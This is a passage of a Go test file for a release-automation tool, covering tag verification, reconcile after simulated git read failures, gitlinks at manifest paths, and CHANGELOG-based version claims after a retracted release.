		gittest.Run(t, w.work, "config", "--unset", "grep.threads")
		if err := f.reconcile(context.Background(), io.Discard); err != nil || refAt(w, doneRef("1.1.0")) == "" {
			t.Errorf("the next reconcile did not adopt the release: %v\n%s", err, log)
		}
	})
	t.Run("the parent's files", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		rc := stopAfterCommit(t, w, f)
		if err := f.tagRelease(context.Background(), rc); err != nil {
			t.Fatal(err)
		}
		arm := breakGit(t, "show", rc.Parent+":CHANGELOG.md")
		arm(true)
		unread(t, f.verifyTag(context.Background(), "refs/tags/v1.1.0", rc.SHA, &bytes.Buffer{}), "could not be checked against the shape a release writes: not adopted", "is not a release's change", "a read the test breaks")
		unread(t, f.reconcile(context.Background(), io.Discard), "could not be checked against the shape a release writes: not adopted", "is not a release's change", "a read the test breaks")
		if refAt(w, doneRef("1.1.0")) != "" {
			t.Fatalf("the unchecked commit was adopted\n%s", log)
		}
		arm(false)
		if err := f.reconcile(context.Background(), io.Discard); err != nil || refAt(w, doneRef("1.1.0")) == "" {
			t.Errorf("the next reconcile did not adopt the release: %v\n%s", err, log)
		}
		// A refusal over a readable parent is a verdict, not a failed read.
		chart, err := f.git.show(rc.Parent, chartFile)
		if err != nil {
			t.Fatal(err)
		}
		if err := f.releaseShape(rc.Parent, "1.1.0", map[string][]byte{chartFile: append(chart, "# more\n"...)}); err == nil || errors.Is(err, errShapeUnread) {
			t.Errorf("a change out of shape over a readable parent = %v, want a refusal", err)
		}
	})
}

// TestAGitlinkAtAManifestPathIsNoCandidate: a gitlink at a shipped
// manifest's path is no file a cut writes (its checkout is an empty
// directory floorsalign cannot read), and git show cannot read it when its
// object is absent: the shape does not take it for a manifest the cut
// leaves behind, which would refuse every cut as a check that could not
// run.
//
// Mutation seen red: releaseCandidates listing every ls-tree entry, blob or
// not.
func TestAGitlinkAtAManifestPathIsNoCandidate(t *testing.T) {
	w := newWorld(t)
	other := filepath.Join(t.TempDir(), "other")
	gittest.Run(t, filepath.Dir(other), "clone", "-q", w.origin, other)
	gittest.Run(t, other, "update-index", "--add", "--cacheinfo", "160000,"+strings.Repeat("1", 40)+",bots/ghost/manifest.yaml")
	cmd := gittest.Cmd(other, "commit-tree", gittest.Run(t, other, "write-tree"), "-p", "HEAD", "-m", "chore(bots): a ghost gitlink")
	cmd.Env = append(cmd.Env, "GIT_COMMITTER_NAME=GitHub", "GIT_COMMITTER_EMAIL=noreply@github.com")
	out, err := cmd.Output()
	if err != nil {
		t.Fatalf("commit-tree: %v", err)
	}
	w.baseSHA = strings.TrimSpace(string(out))
	gittest.Run(t, other, "push", "-q", "origin", w.baseSHA+":refs/heads/main")
	gittest.Run(t, w.work, "pull", "-q", "--ff-only")
	f, log := mustFlow(t, w)
	w.prepare("1.1.0", punctuated, nil)
	if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
		t.Fatalf("publish over a gitlink at a manifest's path: %v\n%s", err, log)
	}
	if refAt(w, doneRef("1.1.0")) == "" {
		t.Errorf("the release did not finish\n%s", log)
	}
}

// TestTheClaimFollowsTheChangelogsRelease: the release a cut follows is the
// newest the parent's CHANGELOG.md carries below the version, as
// floorsalign.Plan reads it — not package.json, which a retraction's remedy
// sets back to an older release. After v1.1.0 is retracted and package.json
// set back to 1.0.0, a pin the retracted cut realigned to "1.1.0" is no
// claim of the 1.2.0 cut, which floorsalign leaves it at (#4402 sister).
//
// Mutation seen red: prev read from package.json (the pin claimed, the
// release refused for leaving it).
func TestTheClaimFollowsTheChangelogsRelease(t *testing.T) {
	parent := memParent(map[string]string{
		"package.json":         "{\"version\": \"1.0.0\"}\n",
		"CHANGELOG.md":         "# Changelog\n\n## [1.1.0](x) (2026-12-15)\n\n* **dsl:** the contract syntax\n\n## [1.0.0](x) (2026-12-14)\n\n* first\n",
		"pkg/parser/floors.go": "package parser\n\nconst ContractSince = \"1.1.0\"\n",
	})
	if err := checkReleaseShape(parent, "1.2.0", map[string][]byte{"package.json": []byte("{\"version\": \"1.2.0\"}\n")}); err != nil {
		t.Fatalf("a pin the retracted cut realigned held the next release back: %v", err)
	}
}

// TestAPatchAfterARetractionClaimsTheRetractedMinor: the release a cut
// follows is the newest the CHANGELOG carries BELOW the version. After v1.1.0
// is retracted and package.json set back to 1.0.0, a v1.0.1 patch follows
// 1.0.0 — its CHANGELOG still carries 1.1.0 above it — and claims the pin
// the retracted cut left at the next minor, "1.1.0", as floorsalign does.
//
// Mutation seen red: the newest release of the CHANGELOG read whatever the
// version (the pin refused as no claim of the patch).
func TestAPatchAfterARetractionClaimsTheRetractedMinor(t *testing.T) {
	parent := memParent(map[string]string{
		"package.json":         "{\"version\": \"1.0.0\"}\n",
		"CHANGELOG.md":         "# Changelog\n\n## [1.1.0](x) (2026-12-15)\n\n* **dsl:** the contract syntax\n\n## [1.0.0](x) (2026-12-14)\n\n* first\n",
		"pkg/parser/floors.go": "package parser\n\nconst ContractSince = \"1.1.0\"\n",
	})
	carried := map[string][]byte{"package.json": []byte("{\"version\": \"1.0.1\"}\n"), "pkg/parser/floors.go": []byte("package parser\n\nconst ContractSince = \"1.0.1\"\n")}
	if err := checkReleaseShape(parent, "1.0.1", carried); err != nil {
		t.Fatalf("the patch after a retraction is refused: %v", err)
	}
}
